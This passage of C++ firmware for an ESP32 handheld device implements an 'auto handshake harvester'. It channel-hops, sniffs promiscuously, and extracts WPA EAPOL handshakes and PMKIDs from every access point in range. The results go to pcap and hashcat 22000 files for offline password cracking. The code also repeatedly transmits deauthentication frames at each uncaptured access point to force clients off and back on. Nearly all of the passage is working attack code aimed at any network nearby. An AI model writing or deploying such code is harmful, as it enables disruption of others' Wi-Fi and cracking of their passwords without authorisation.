            writeRecord(pool[idx]); extractEapol(pool[idx].data, pool[idx].len); xQueueSend(freeQ, &idx, 0);
          }
          hsFile.flush();
        }
        write22000();                                   // export hashcat 22000 before closing
        crackableEAPOL = haveAnonce && haveM2full;
        crackablePMKID = havePmkid;
        hsStop(); state = HS_DONE; drawDone(); break;
      }
      // exit is handled by the menu (BTN_SELECT), which calls HandshakeCapture::exit()
      delay(120);
      break;
    }

    case HS_DONE:
    case HS_ERR: {
      // nothing to do; BTN_SELECT (handled by menu) returns to the submenu
      delay(80);
      break;
    }

    default: break;
  }
}

// ═══════════════════════ AUTO HANDSHAKE HARVESTER ═══════════════════════
// Channel-hops and captures EAPOL/PMKID from EVERY AP in range to one pcap+22000.
struct Cap {
  uint8_t bssid[6]; char ssid[20]; uint8_t ch;
  bool m1,m2,m3,m4, havePmkid, haveAnonce, haveM2, done, logged;
  uint8_t pmkid[16], anonce[32], mic[16], m2eapol[200]; int m2len;
};
static Cap caps[12];
static int  capN = 0;
static uint8_t curCh = 1;
static uint32_t chHopMs = 0, apDeauthMs = 0;
static int harvestCount = 0;
static String harvest22000;

static Cap* findCap(const uint8_t* bssid) {
  for (int i = 0; i < capN; i++) if (!memcmp(caps[i].bssid, bssid, 6)) return &caps[i];
  if (capN >= (int)(sizeof(caps)/sizeof(caps[0]))) return nullptr;
  Cap* c = &caps[capN++];
  memset(c, 0, sizeof(Cap));
  memcpy(c->bssid, bssid, 6); strcpy(c->ssid, "<hidden>"); c->ch = curCh;
  return c;
}

// append one AP's hashcat 22000 line(s)
static void writeApLine(Cap* c) {
  if (!(c->havePmkid || (c->haveAnonce && c->haveM2))) return;
  File f = sdOpenWrite(harvest22000.c_str());
  if (!f) return;
  f.seek(f.size());
  char apx[13], stax[13], esx[66], buf[800];
  toHex(c->bssid, 6, apx); toHex(c->bssid, 6, stax);   // STA unknown here -> reuse AP (hashcat ok)
  toHex((const uint8_t*)c->ssid, strlen(c->ssid), esx);
  if (c->havePmkid) { char pmx[33]; toHex(c->pmkid,16,pmx);
    snprintf(buf,sizeof(buf),"WPA*01*%s*%s*%s*%s***\n",pmx,apx,stax,esx); f.print(buf); }
  if (c->haveAnonce && c->haveM2) {
    uint8_t cp[200]; memcpy(cp,c->m2eapol,c->m2len); if (c->m2len>=97) memset(cp+81,0,16);
    char micx[33],anx[65],eapx[420]; toHex(c->mic,16,micx); toHex(c->anonce,32,anx); toHex(cp,c->m2len,eapx);
    snprintf(buf,sizeof(buf),"WPA*02*%s*%s*%s*%s*%s*%s*00\n",micx,apx,stax,esx,anx,eapx); f.print(buf);
  }
  f.flush(); f.close();
}

static void harvestExtract(const uint8_t* p, int len) {
  const uint8_t fc = p[0];
  const uint8_t* bssid = p + 16;              // addr3
  if (fc == 0x80) {                           // beacon -> learn SSID
    Cap* c = findCap(bssid); if (!c) return;
    int o = 36;                               // 24 hdr + 12 fixed params
    if (o + 2 <= len && p[o] == 0x00) {       // SSID tag
      int sl = p[o+1]; if (sl > 19) sl = 19;
      if (o + 2 + sl <= len && sl > 0) { memcpy(c->ssid, p+o+2, sl); c->ssid[sl]=0; }
    }
    return;
  }
  int eo = findEapol(p, len); if (eo < 0) return;
  const uint8_t* e = p + eo; int avail = len - eo; if (avail < 99) return;
  Cap* c = findCap(bssid); if (!c) return;
  int m = eapolMsg(e, avail);
  if (m==1) { c->m1=true; memcpy(c->anonce,e+17,32); c->haveAnonce=true;
    uint16_t kd=((uint16_t)e[97]<<8)|e[98];
    if (kd>=20 && 99+kd<=avail){ const uint8_t* k=e+99;
      for(int i=0;i+20<=kd;i++) if(k[i]==0&&k[i+1]==0x0F&&k[i+2]==0xAC&&k[i+3]==0x04){ memcpy(c->pmkid,k+i+4,16); if(nonZero(c->pmkid,16)) c->havePmkid=true; break; } }
  } else if (m==2) { c->m2=true; memcpy(c->mic,e+81,16);
    int el=4+(((int)e[2]<<8)|e[3]); if(el>=99 && el<=(int)sizeof(c->m2eapol) && eo+el<=len){ memcpy(c->m2eapol,e,el); c->m2len=el; c->haveM2=true; } }
  else if (m==3) c->m3=true; else if (m==4) c->m4=true;
}

static void startSniffHarvest() {
  if (!pool)   pool   = (Slot*)malloc(sizeof(Slot) * HS_QLEN);
  if (!freeQ)  freeQ  = xQueueCreate(HS_QLEN, sizeof(uint8_t));
  if (!writeQ) writeQ = xQueueCreate(HS_QLEN, sizeof(uint8_t));
  if (pool && freeQ) { for (uint8_t i = 0; i < HS_QLEN; i++) xQueueSend(freeQ, &i, 0); }
  bleStackShutdown();   // free radio from BLE so promiscuous RX works
  WiFi.mode(WIFI_STA); WiFi.disconnect(); delay(50);
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&sniffer);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);
}

static void startAuto() {
  capN = harvestCount = 0; curCh = 1; eapolCount = droppedCount = 0;
  chHopMs = apDeauthMs = 0;
  // one capture file for the whole run
  strncpy(target.ssid, "harvest", sizeof(target.ssid)); memset(target.bssid, 0, 6); target.ch = 1;
  hsLogging = openPcap();
  if (!hsLogging) {
    state = HS_ERR; header("SD error"); hsFont(); tft.setTextColor(C_RED,C_BG);
    tft.setCursor(6, HS_HEADER_Y+22); tft.print("No SD / open failed");
    hsNav(nullptr,nullptr,"Back",nullptr,nullptr); return;
  }
  harvest22000 = hsPath; harvest22000.replace(".pcap", ".22000");
  harvestMode = true;
  startSniffHarvest();
  header("Auto Harvest", false, C_GRN);
  hsNav(nullptr, nullptr, "Stop", nullptr, nullptr);
  hsLogClear();
  hsLog("[*] auto harvest started", C_ORA);
  hsLog("[*] hopping channels, deauth on", C_GRY);
  hsLog("[*] saving all APs to SD...");
  state = HS_AUTO;
}

static void harvestTick() {
  if (!harvestMode) { delay(80); return; }   // setup failed (e.g. SD) -> idle until exit
  // drain: write to pcap + extract per-AP
  if (writeQ && freeQ && pool) {
    uint8_t idx; int drained = 0;
    while (drained < 8 && xQueueReceive(writeQ, &idx, 0) == pdTRUE) {
      writeRecord(pool[idx]); harvestExtract(pool[idx].data, pool[idx].len);
      xQueueSend(freeQ, &idx, 0); drained++;
    }
    if (drained) hsFile.flush();
  }
  // report finished APs
  for (int i = 0; i < capN; i++) {
    Cap* c = &caps[i];
    if (!c->done && ((c->m2 && (c->m1 || c->m3)) || c->havePmkid)) {
      c->done = true;
      if (!c->logged) {
        c->logged = true; harvestCount++;
        writeApLine(c);
        char l[48]; snprintf(l, sizeof(l), "[+] %.16s  %s", c->ssid, c->havePmkid ? "PMKID" : "M1+M2");
        hsLog(l, C_GRN);
      }
    }
  }
  uint32_t now = millis();
  // deauth APs seen on the current channel to force reconnects
  if (now - apDeauthMs > 1200) {
    apDeauthMs = now;
    for (int i = 0; i < capN; i++) if (caps[i].ch == curCh && !caps[i].done) {
      memcpy(&deauthFrame[10], caps[i].bssid, 6); memcpy(&deauthFrame[16], caps[i].bssid, 6);
      for (uint8_t k = 0; k < 3; k++) { esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof(deauthFrame), false); delay(2); }
    }
  }
  // hop channel every 2.5 s
  if (now - chHopMs > 2500) {
    chHopMs = now;
    curCh = (curCh % 13) + 1;
    esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);
    char l[40]; snprintf(l, sizeof(l), "[*] ch%d  APs:%d  caught:%d", curCh, capN, harvestCount);
    hsLog(l, C_GRY);
  }
  delay(60);
}

void exit() { harvestMode = false; hsStop(); }

} // namespace HandshakeCapture
